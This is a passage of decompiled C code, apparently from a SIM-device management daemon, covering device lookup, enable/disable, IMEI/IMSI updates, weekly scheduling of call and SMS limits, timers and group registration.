      local_14 = local_14 + 1;
    }
    *(int *)(iVar3 + 0x28) = param_15;
  }
  if (*(char *)(iVar3 + 0x18) != param_11) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x18) = param_11;
  if (*(char *)(iVar3 + 0x19) != param_12) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x19) = param_12;
  if (*(char *)(iVar3 + 0x1a) != param_13) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x1a) = param_13;
  if (*(char *)(iVar3 + 0x1b) != param_14) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x1b) = param_14;
  if (local_14 != 0) {
    cli_update(param_1,param_2,param_6);
  }
  return 0;
}



/* FUNCTION dev_disable @ 08049d2f */

undefined4 dev_disable(int param_1,int param_2,char param_3,char param_4)

{
  char cVar1;
  int iVar2;
  undefined4 local_24;
  int local_14;
  
  dlog(0,"dev_disable","dev.c",0xa7,"id=%d type=%d disable=%d",param_2,param_3,param_4);
  if (param_3 == '\x01') {
    local_24 = *(undefined4 *)(param_1 + 0xc);
  }
  else {
    local_24 = *(undefined4 *)(param_1 + 0x10);
  }
  local_14 = datalist_first(local_24);
  while( true ) {
    if (local_14 == 0) {
      return 0xffffffff;
    }
    iVar2 = datalist_itdata(local_14);
    if ((iVar2 != 0) && (*(int *)(iVar2 + 4) == param_2)) break;
    local_14 = datalist_next(local_14);
  }
  cVar1 = *(char *)(iVar2 + 0x10);
  *(char *)(iVar2 + 0x10) = param_4;
  if (cVar1 != param_4) {
    cli_disable(param_1,param_2,param_3,param_4);
  }
  return 0;
}



/* FUNCTION dev_network_checking @ 08049e49 */

undefined4 dev_network_checking(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  dlog(0,"dev_network_checking","dev.c",0xbd,"id=%d type=%d",param_2,param_3);
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 8);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0xffffffff;
    }
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 0x28) == param_2)) break;
    local_10 = datalist_next(local_10);
  }
  start_network_checking(iVar1);
  return 0;
}



/* FUNCTION dev_reset_call_limit @ 08049f13 */

undefined4 dev_reset_call_limit(int param_1,int param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int local_54;
  int local_50;
  int local_38;
  int local_34;
  int local_24;
  
  iVar1 = get_dev(param_1,param_2,1);
  if (iVar1 != 0) {
    dev_sch_set(iVar1,param_3);
  }
  local_24 = datalist_first(*(undefined4 *)(param_1 + 4));
  while( true ) {
    if (local_24 == 0) {
      local_24 = datalist_first(*(undefined4 *)(param_1 + 0xc));
      while( true ) {
        if (local_24 == 0) {
          return 0xffffffff;
        }
        iVar1 = datalist_itdata(local_24);
        if ((iVar1 != 0) && (*(int *)(iVar1 + 4) == param_2)) break;
        local_24 = datalist_next(local_24);
      }
      iVar2 = get_sim_current_sch(iVar1);
      if (iVar2 != 0) {
        if (param_3 != 0) {
          *(undefined4 *)(iVar2 + 0x1c) = *(undefined4 *)(iVar2 + 0x14);
          *(undefined4 *)(iVar2 + 0x20) = *(undefined4 *)(iVar2 + 0x18);
          *(undefined4 *)(iVar2 + 0x28) = *(undefined4 *)(iVar2 + 0x24);
        }
        if (*(int *)(iVar2 + 0x1c) == -1) {
          local_38 = -1;
        }
        else {
          local_38 = *(int *)(iVar2 + 0x1c) / 0x3c;
        }
        if (*(int *)(iVar1 + 0x20) == -1) {
          local_34 = -1;
        }
        else {
          local_34 = *(int *)(iVar1 + 0x20) / 0x3c;
        }
        send_dev_called_time
                  (*(undefined4 *)(param_1 + 0x14),param_2,local_34,local_38,
                   *(undefined4 *)(iVar2 + 0x20),(int)*(char *)(iVar1 + 0x18),
                   (int)*(char *)(iVar1 + 0x19),(int)*(char *)(iVar1 + 0x1a));
        send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),param_2,*(undefined4 *)(iVar1 + 0x28),
                           *(undefined4 *)(iVar2 + 0x24));
      }
      return 0;
    }
    iVar1 = datalist_itdata(local_24);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 0x28) == param_2)) break;
    local_24 = datalist_next(local_24);
  }
  if (*(int *)(iVar1 + 0x98) != 0) {
    if (param_3 != 0) {
      *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x1c) =
           *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x14);
      *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x20) =
           *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x18);
      *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x28) =
           *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x24);
    }
    if (*(int *)(iVar1 + 0x60) != 0) {
      send_limit_time(*(undefined4 *)(iVar1 + 0x60),0x2d,*(undefined4 *)(iVar1 + 0x7c),
                      *(undefined4 *)(iVar1 + 0x80),*(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x1c),
                      *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x20),(int)*(char *)(iVar1 + 0x88),
                      (int)*(char *)(iVar1 + 0x89),(int)*(char *)(iVar1 + 0x8a),
                      (int)*(char *)(iVar1 + 0x8b),1);
      send_limit_sms(*(undefined4 *)(iVar1 + 0x60),0x2e,*(undefined4 *)(iVar1 + 0x84),
                     *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x28),1);
    }
    if (*(int *)(*(int *)(iVar1 + 0x98) + 0x1c) == -1) {
      local_54 = -1;
    }
    else {
      local_54 = *(int *)(*(int *)(iVar1 + 0x98) + 0x1c) / 0x3c;
    }
    if (*(int *)(iVar1 + 0x7c) == -1) {
      local_50 = -1;
    }
    else {
      local_50 = *(int *)(iVar1 + 0x7c) / 0x3c;
    }
    send_dev_called_time
              (*(undefined4 *)(param_1 + 0x14),param_2,local_50,local_54,
               *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x20),(int)*(char *)(iVar1 + 0x88),
               (int)*(char *)(iVar1 + 0x89),(int)*(char *)(iVar1 + 0x8a));
    send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),param_2,*(undefined4 *)(iVar1 + 0x84),
                       *(undefined4 *)(*(int *)(iVar1 + 0x98) + 0x24));
    sim_sch_set(iVar1,param_3);
    if (*(int *)(iVar1 + 0x34) == 0) {
      scheduler(param_1);
    }
    else {
      scheduler_fixed2(param_1);
    }
  }
  return 0;
}



/* FUNCTION dev_get_key @ 0804a42d */

undefined4 dev_get_key(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0xc);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x10);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 4) == param_2)) break;
    local_10 = datalist_next(local_10);
  }
  return *(undefined4 *)(iVar1 + 0x2c);
}



/* FUNCTION get_dev @ 0804a4b3 */

int get_dev(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0xc);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x10);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 4) == param_2)) break;
    local_10 = datalist_next(local_10);
  }
  return iVar1;
}



/* FUNCTION dev_activing @ 0804a536 */

void dev_activing(int param_1,int param_2,char param_3)

{
  int *piVar1;
  int iVar2;
  undefined4 local_20;
  int local_18;
  
  if (param_3 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 8);
  }
  local_18 = datalist_first(local_20);
  while( true ) {
    if (local_18 == 0) {
      return;
    }
    piVar1 = (int *)datalist_itdata(local_18);
    if ((param_3 == '\x01') && (iVar2 = get_dev(param_1,param_2,1), iVar2 != 0)) {
      dev_sch_set(iVar2,0);
    }
    if ((piVar1 != (int *)0x0) && (piVar1[10] == param_2)) break;
    local_18 = datalist_next(local_18);
  }
  piVar1[0x1a] = 0;
  piVar1[0x19] = 0;
  *(undefined2 *)(piVar1 + 0x27) = 0;
  stop_timer(piVar1[6]);
  if (param_3 == '\x01') {
    sim_sch_set(piVar1,0);
    send_sys_state(*(undefined4 *)(*piVar1 + 0x14),(short)piVar1[0xb],piVar1[10],0,"SIM sleep 0");
  }
  if (piVar1[0xd] == 0) {
    scheduler(param_1);
    return;
  }
  scheduler_fixed2(param_1);
  return;
}



/* FUNCTION dev_imei_imsi @ 0804a69b */

void dev_imei_imsi(int param_1,int param_2,char *param_3,char *param_4)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  int local_10;
  bool local_5;
  
  local_10 = datalist_first(*(undefined4 *)(param_1 + 0xc));
  while( true ) {
    if (local_10 == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_10);
    if ((iVar1 != 0) && (*(int *)(iVar1 + 4) == param_2)) break;
    local_10 = datalist_next(local_10);
  }
  if (*(int *)(iVar1 + 0x30) == 0) {
    local_5 = true;
  }
  else {
    iVar2 = strcmp(*(char **)(iVar1 + 0x30),param_3);
    local_5 = iVar2 == 0;
    free(*(void **)(iVar1 + 0x30));
  }
  if ((param_3 != (char *)0x0) && (*param_3 != '\0')) {
    pcVar3 = strdup(param_3);
    *(char **)(iVar1 + 0x30) = pcVar3;
  }
  if (*(int *)(iVar1 + 0x34) == 0) {
    local_5 = (bool)(local_5 + '\x01');
  }
  else {
    iVar2 = strcmp(*(char **)(iVar1 + 0x34),param_4);
    if (iVar2 == 0) {
      local_5 = (bool)(local_5 + '\x01');
    }
    free(*(void **)(iVar1 + 0x34));
  }
  if ((param_4 != (char *)0x0) && (*param_4 != '\0')) {
    pcVar3 = strdup(param_4);
    *(char **)(iVar1 + 0x34) = pcVar3;
  }
  if (local_5 == false) {
    return;
  }
  cli_update(param_1,param_2,1);
  return;
}



/* FUNCTION sim_sch_add @ 0804a7da */

void sim_sch_add(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5,undefined4 param_6,int param_7,undefined4 param_8,
                undefined4 param_9)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  
  if (*(char *)((int)param_1 + 0xe) != '\x02') {
    puVar1 = malloc(0x2c);
    if (puVar1 == (undefined4 *)0x0) {
      logsyserr(0,"sim_sch_add","dev.c",0x15e);
    }
    else {
      puVar3 = puVar1;
      for (iVar2 = 0xb; iVar2 != 0; iVar2 = iVar2 + -1) {
        *puVar3 = 0;
        puVar3 = puVar3 + 1;
      }
      *puVar1 = param_2;
      puVar1[1] = param_3;
      puVar1[3] = param_4;
      puVar1[2] = param_5;
      puVar1[4] = param_6;
      if (0 < param_7) {
        param_7 = param_7 * 0x3c;
      }
      puVar1[5] = param_7;
      puVar1[6] = param_8;
      puVar1[7] = param_7;
      puVar1[8] = param_8;
      puVar1[9] = param_9;
      puVar1[10] = param_9;
      datalist_append(param_1[0xe],puVar1);
      cli_update(*param_1,param_1[1],*(undefined1 *)((int)param_1 + 0xe));
      dev_sch_set(param_1,0);
      dlog(0,"sim_sch_add","dev.c",0x172,
           "dev%d add sch: wday%d %02d:%02d-%02d:%02d time_limit=%d count_limit=%d sms_limit=%d",
           param_1[1],*puVar1,puVar1[1],puVar1[3],puVar1[2],puVar1[4],puVar1[5],puVar1[6],puVar1[9])
      ;
    }
  }
  return;
}



/* FUNCTION dev_schedule_update @ 0804a9ae */

void dev_schedule_update(int param_1)

{
  stop_timer(*(undefined4 *)(param_1 + 0x3c));
  dev_sch_set(param_1,1);
  return;
}



/* FUNCTION dev_sch_set @ 0804a9d7 */

void dev_sch_set(int param_1,int param_2)

{
  time_t local_24;
  int local_20;
  tm *local_1c;
  int *local_18;
  int local_14;
  uint *local_10;
  int local_c;
  
  if (param_1 != 0) {
    local_24 = time((time_t *)0x0);
    local_1c = localtime(&local_24);
    if (*(int *)(param_1 + 0x38) != 0) {
      for (local_20 = datalist_first(*(undefined4 *)(param_1 + 0x38)); local_20 != 0;
          local_20 = datalist_next(local_20)) {
        local_18 = (int *)datalist_itdata(local_20);
        if ((local_18 != (int *)0x0) && (*local_18 == local_1c->tm_wday)) {
          local_14 = 0;
          if ((local_18[1] != local_18[2]) &&
             ((local_1c->tm_hour == local_18[1] && ((uint)local_18[3] <= (uint)local_1c->tm_min))))
          {
            local_14 = (local_18[2] - local_1c->tm_hour) * 0xe10 + local_18[4] * 0x3c +
                       (0x3c - local_1c->tm_min) * 0x3c + -0xe0e;
            stop_timer(*(undefined4 *)(param_1 + 0x3c));
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_14 * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            if (param_2 == 0) {
              return;
            }
            local_18[7] = local_18[5];
            local_18[8] = local_18[6];
            return;
          }
          if (((local_18[1] != local_18[2]) && (local_1c->tm_hour == local_18[2])) &&
             ((uint)local_1c->tm_min < (uint)local_18[4])) {
            stop_timer(*(undefined4 *)(param_1 + 0x3c));
            local_14 = (local_18[4] - local_1c->tm_min) * 0x3c + 2;
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_14 * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            if (param_2 == 0) {
              return;
            }
            local_18[7] = local_18[5];
            local_18[8] = local_18[6];
            return;
          }
          if (((local_18[1] != local_18[2]) && ((uint)local_18[1] < (uint)local_1c->tm_hour)) &&
             ((uint)local_1c->tm_hour < (uint)local_18[2])) {
            stop_timer(*(undefined4 *)(param_1 + 0x3c));
            local_14 = (local_18[2] - local_1c->tm_hour) * 0xe10 + local_18[4] * 0x3c +
                       (0x3c - local_1c->tm_min) * 0x3c + -0xe0e;
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_14 * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            if (param_2 == 0) {
              return;
            }
            local_18[7] = local_18[5];
            local_18[8] = local_18[6];
            return;
          }
          if (((local_18[1] == local_18[2]) && (local_1c->tm_hour == local_18[1])) &&
             (((uint)local_18[3] <= (uint)local_1c->tm_min &&
              ((uint)local_1c->tm_min < (uint)local_18[4])))) {
            stop_timer(*(undefined4 *)(param_1 + 0x3c));
            local_14 = (local_18[4] - local_1c->tm_min) * 0x3c + 2;
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_14 * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            if (param_2 == 0) {
              return;
            }
            local_18[7] = local_18[5];
            local_18[8] = local_18[6];
            return;
          }
        }
      }
      for (local_20 = datalist_first(*(undefined4 *)(param_1 + 0x38)); local_20 != 0;
          local_20 = datalist_next(local_20)) {
        local_10 = (uint *)datalist_itdata(local_20);
        local_c = 0;
        if ((local_10 == (uint *)0x0) || (*local_10 != local_1c->tm_wday)) {
          if ((uint)local_1c->tm_wday < *local_10) {
            local_c = local_10[1] * 0xe10 + local_10[3] * 0x3c +
                      (*local_10 - local_1c->tm_wday) * 0x15180 +
                      (0x3c - local_1c->tm_min) * 0x3c + (0x17 - local_1c->tm_hour) * 0xe10 +
                      -0x1517e;
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_c * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            return;
          }
        }
        else {
          if ((uint)local_1c->tm_hour < local_10[1]) {
            stop_timer(*(undefined4 *)(param_1 + 0x3c));
            local_c = (local_10[1] - local_1c->tm_hour) * 0xe10 + local_10[3] * 0x3c +
                      (0x3c - local_1c->tm_min) * 0x3c + -0xe0e;
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_c * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            return;
          }
          if ((local_1c->tm_hour == local_10[1]) && ((uint)local_1c->tm_min < local_10[3])) {
            stop_timer(*(undefined4 *)(param_1 + 0x3c));
            local_c = (local_10[3] - local_1c->tm_min) * 0x3c + 2;
            set_timer_interval(*(undefined4 *)(param_1 + 0x3c),local_c * 1000);
            start_timer(*(undefined4 *)(param_1 + 0x3c),0xffffffff);
            return;
          }
        }
      }
    }
  }
  return;
}



/* FUNCTION set_timer_interval @ 0804b097 */

void set_timer_interval(undefined4 *param_1,undefined4 param_2)

{
  *param_1 = param_2;
  return;
}



/* FUNCTION sim_sch_set @ 0804b0a4 */

void sim_sch_set(int *param_1,int param_2)

{
  char local_ac [128];
  time_t local_2c;
  int local_28;
  tm *local_24;
  int *local_20;
  int local_1c;
  uint *local_18;
  int local_14;
  
  local_2c = time((time_t *)0x0);
  local_24 = localtime(&local_2c);
  param_1[0x26] = 0;
  *(undefined1 *)(param_1 + 0x24) = 1;
  if (param_1[0x23] != 0) {
    for (local_28 = datalist_first(param_1[0x23]); local_28 != 0; local_28 = datalist_next(local_28)
        ) {
      local_20 = (int *)datalist_itdata(local_28);
      if ((local_20 != (int *)0x0) && (*local_20 == local_24->tm_wday)) {
        local_1c = 0;
        if ((local_20[1] != local_20[2]) &&
           ((local_24->tm_hour == local_20[1] && ((uint)local_20[3] <= (uint)local_24->tm_min)))) {
          local_1c = (local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                     (0x3c - local_24->tm_min) * 0x3c + -0xe0e;
          stop_timer(param_1[0x25]);
          set_timer_interval(param_1[0x25],local_1c * 1000);
          start_timer(param_1[0x25],0xffffffff);
          param_1[0x26] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
            local_20[10] = local_20[9];
          }
          if (((local_20[7] == 0) || (local_20[8] == 0)) || (local_20[10] == 0)) {
            *(undefined1 *)(param_1 + 0x24) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,
                   "SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d limit_sms %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x26] + 0x14),*(int *)(param_1[0x26] + 0x18),
                   *(int *)(param_1[0x26] + 0x24));
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          dlog(0,"sim_sch_set","dev.c",0x20b,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d rm_sms=%d cli->active=%d"
               ,param_1[10],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               local_20[10],(int)(char)param_1[0x24]);
          return;
        }
        if (((local_20[1] != local_20[2]) && (local_24->tm_hour == local_20[2])) &&
           ((uint)local_24->tm_min < (uint)local_20[4])) {
          stop_timer(param_1[0x25]);
          local_1c = (local_20[4] - local_24->tm_min) * 0x3c + 2;
          set_timer_interval(param_1[0x25],local_1c * 1000);
          start_timer(param_1[0x25],0xffffffff);
          param_1[0x26] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
            local_20[10] = local_20[9];
          }
          if (((local_20[7] == 0) || (local_20[8] == 0)) || (local_20[10] == 0)) {
            *(undefined1 *)(param_1 + 0x24) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,
                   "SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d limit_sms %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x26] + 0x14),*(int *)(param_1[0x26] + 0x18),
                   *(int *)(param_1[0x26] + 0x24));
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          dlog(0,"sim_sch_set","dev.c",0x21b,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d rm_sms=%d cli->active=%d"
               ,param_1[10],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               local_20[10],(int)(char)param_1[0x24]);
          return;
        }
        if (((local_20[1] != local_20[2]) && ((uint)local_20[1] < (uint)local_24->tm_hour)) &&
           ((uint)local_24->tm_hour < (uint)local_20[2])) {
          stop_timer(param_1[0x25]);
          local_1c = (local_20[2] - local_24->tm_hour) * 0xe10 + local_20[4] * 0x3c +
                     (0x3c - local_24->tm_min) * 0x3c + -0xe0e;
          set_timer_interval(param_1[0x25],local_1c * 1000);
          start_timer(param_1[0x25],0xffffffff);
          param_1[0x26] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
            local_20[10] = local_20[9];
          }
          if (((local_20[7] == 0) || (local_20[8] == 0)) || (local_20[10] == 0)) {
            *(undefined1 *)(param_1 + 0x24) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,
                   "SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d limit_sms %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x26] + 0x14),*(int *)(param_1[0x26] + 0x18),
                   *(int *)(param_1[0x26] + 0x24));
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          dlog(0,"sim_sch_set","dev.c",0x22b,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d rm_sms=%d cli->active=%d"
               ,param_1[10],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               local_20[10],(int)(char)param_1[0x24]);
          return;
        }
        if (((local_20[1] == local_20[2]) && (local_24->tm_hour == local_20[1])) &&
           (((uint)local_20[3] <= (uint)local_24->tm_min &&
            ((uint)local_24->tm_min < (uint)local_20[4])))) {
          stop_timer(param_1[0x25]);
          local_1c = (local_20[4] - local_24->tm_min) * 0x3c + 2;
          set_timer_interval(param_1[0x25],local_1c * 1000);
          start_timer(param_1[0x25],0xffffffff);
          param_1[0x26] = (int)local_20;
          if (param_2 != 0) {
            local_20[7] = local_20[5];
            local_20[8] = local_20[6];
            local_20[10] = local_20[9];
          }
          if (((local_20[7] == 0) || (local_20[8] == 0)) || (local_20[10] == 0)) {
            *(undefined1 *)(param_1 + 0x24) = 0;
          }
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,
                         "SIM scheduler start");
          snprintf(local_ac,0x80,
                   "SIM schedule %02d:%02d-%02d:%02d work %d limit_t %d limit_c %d limit_sms %d",
                   local_20[1],local_20[3],local_20[2],local_20[4],local_1c,
                   *(int *)(param_1[0x26] + 0x14),*(int *)(param_1[0x26] + 0x18),
                   *(int *)(param_1[0x26] + 0x24));
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          dlog(0,"sim_sch_set","dev.c",0x23b,
               "dev%d active l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d work_int=%d rm_time=%d rm_count=%d cli->active=%d"
               ,param_1[10],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_20,
               local_20[1],local_20[3],local_20[2],local_20[4],local_1c,local_20[7],local_20[8],
               (int)(char)param_1[0x24]);
          return;
        }
      }
    }
    checkpoint(0,"sim_sch_set","dev.c",0x241);
    for (local_28 = datalist_first(param_1[0x23]); local_28 != 0; local_28 = datalist_next(local_28)
        ) {
      local_18 = (uint *)datalist_itdata(local_28);
      local_14 = 0;
      if ((local_18 == (uint *)0x0) || (*local_18 != local_24->tm_wday)) {
        if ((uint)local_24->tm_wday < *local_18) {
          local_14 = local_18[1] * 0xe10 + local_18[3] * 0x3c +
                     (*local_18 - local_24->tm_wday) * 0x15180 +
                     (0x3c - local_24->tm_min) * 0x3c + (0x17 - local_24->tm_hour) * 0xe10 +
                     -0x1517e;
          set_timer_interval(param_1[0x25],local_14 * 1000);
          start_timer(param_1[0x25],0xffffffff);
          snprintf(local_ac,0x80,"SIM next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],
                   local_18[3],local_18[2],local_18[4],local_14);
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          return;
        }
      }
      else {
        if ((uint)local_24->tm_hour < local_18[1]) {
          stop_timer(param_1[0x25]);
          local_14 = (local_18[1] - local_24->tm_hour) * 0xe10 + local_18[3] * 0x3c +
                     (0x3c - local_24->tm_min) * 0x3c + -0xe0e;
          set_timer_interval(param_1[0x25],local_14 * 1000);
          start_timer(param_1[0x25],0xffffffff);
          snprintf(local_ac,0x80,"SIM next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],
                   local_18[3],local_18[2],local_18[4],local_14);
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          dlog(0,"sim_sch_set","dev.c",0x24c,
               "dev%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
               ,param_1[10],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
               local_18[1],local_18[3],local_18[2],local_18[4],local_14);
          return;
        }
        if ((local_24->tm_hour == local_18[1]) && ((uint)local_24->tm_min < local_18[3])) {
          stop_timer(param_1[0x25]);
          local_14 = (local_18[3] - local_24->tm_min) * 0x3c + 2;
          set_timer_interval(param_1[0x25],local_14 * 1000);
          start_timer(param_1[0x25],0xffffffff);
          snprintf(local_ac,0x80,"SIM next schedule %02d:%02d-%02d:%02d wait %d",local_18[1],
                   local_18[3],local_18[2],local_18[4],local_14);
          send_sys_state(*(undefined4 *)(*param_1 + 0x14),(short)param_1[0xb],param_1[10],0,local_ac
                        );
          dlog(0,"sim_sch_set","dev.c",0x255,
               "dev%d inactive l_time->tm_wday=%d l_time->tm_hour=%d l_time->tm_min=%d, sch->day=%d sch->start_h=%d sch->start_m=%d sch->end_h=%d sch->end_min=%d waiting_int=%d"
               ,param_1[10],local_24->tm_wday,local_24->tm_hour,local_24->tm_min,*local_18,
               local_18[1],local_18[3],local_18[2],local_18[4],local_14);
          return;
        }
      }
    }
  }
  return;
}



/* FUNCTION get_sim_current_sch @ 0804c457 */

int * get_sim_current_sch(int param_1)

{
  time_t local_14;
  int local_10;
  tm *local_c;
  int *local_8;
  
  local_14 = time((time_t *)0x0);
  local_c = localtime(&local_14);
  local_10 = datalist_first(*(undefined4 *)(param_1 + 0x38));
  do {
    if (local_10 == 0) {
      return (int *)0x0;
    }
    local_8 = (int *)datalist_itdata(local_10);
    if ((local_8 != (int *)0x0) && (*local_8 == local_c->tm_wday)) {
      if ((local_8[1] != local_8[2]) &&
         ((local_c->tm_hour == local_8[1] && ((uint)local_8[3] <= (uint)local_c->tm_min)))) {
        return local_8;
      }
      if (((local_8[1] != local_8[2]) && (local_c->tm_hour == local_8[2])) &&
         ((uint)local_c->tm_min < (uint)local_8[4])) {
        return local_8;
      }
      if (((local_8[1] != local_8[2]) && ((uint)local_8[1] < (uint)local_c->tm_hour)) &&
         ((uint)local_c->tm_hour < (uint)local_8[2])) {
        return local_8;
      }
      if (((local_8[1] == local_8[2]) && (local_c->tm_hour == local_8[1])) &&
         (((uint)local_8[3] <= (uint)local_c->tm_min && ((uint)local_c->tm_min < (uint)local_8[4])))
         ) {
        return local_8;
      }
    }
    local_10 = datalist_next(local_10);
  } while( true );
}



/* FUNCTION groups_init @ 0804c5e8 */

void groups_init(void)

{
  int local_8;
  
  for (local_8 = 0; local_8 < 0x400; local_8 = local_8 + 1) {
    *(undefined4 *)(groups + local_8 * 4) = 0;
  }
  return;
}



/* FUNCTION register_group @ 0804c614 */

int register_group(int param_1,int param_2)

{
  int local_8;
  
  if (param_1 < 0x400) {
    if ((*(int *)(groups + param_1 * 4) == 0) || (*(int *)(groups + param_1 * 4) == param_2)) {
      *(int *)(groups + param_1 * 4) = param_2;
      local_8 = param_1;
    }
    else {
      local_8 = -1;
    }
  }
  else {
    local_8 = -1;
  }
  return local_8;
}



/* FUNCTION unregister_group @ 0804c66a */

undefined4 unregister_group(int param_1)

{
  undefined4 local_8;
  
  if (param_1 < 0x400) {
    if (*(int *)(groups + param_1 * 4) == 0) {
      local_8 = 0xffffffff;
    }
    else {
      *(undefined4 *)(groups + param_1 * 4) = 0;
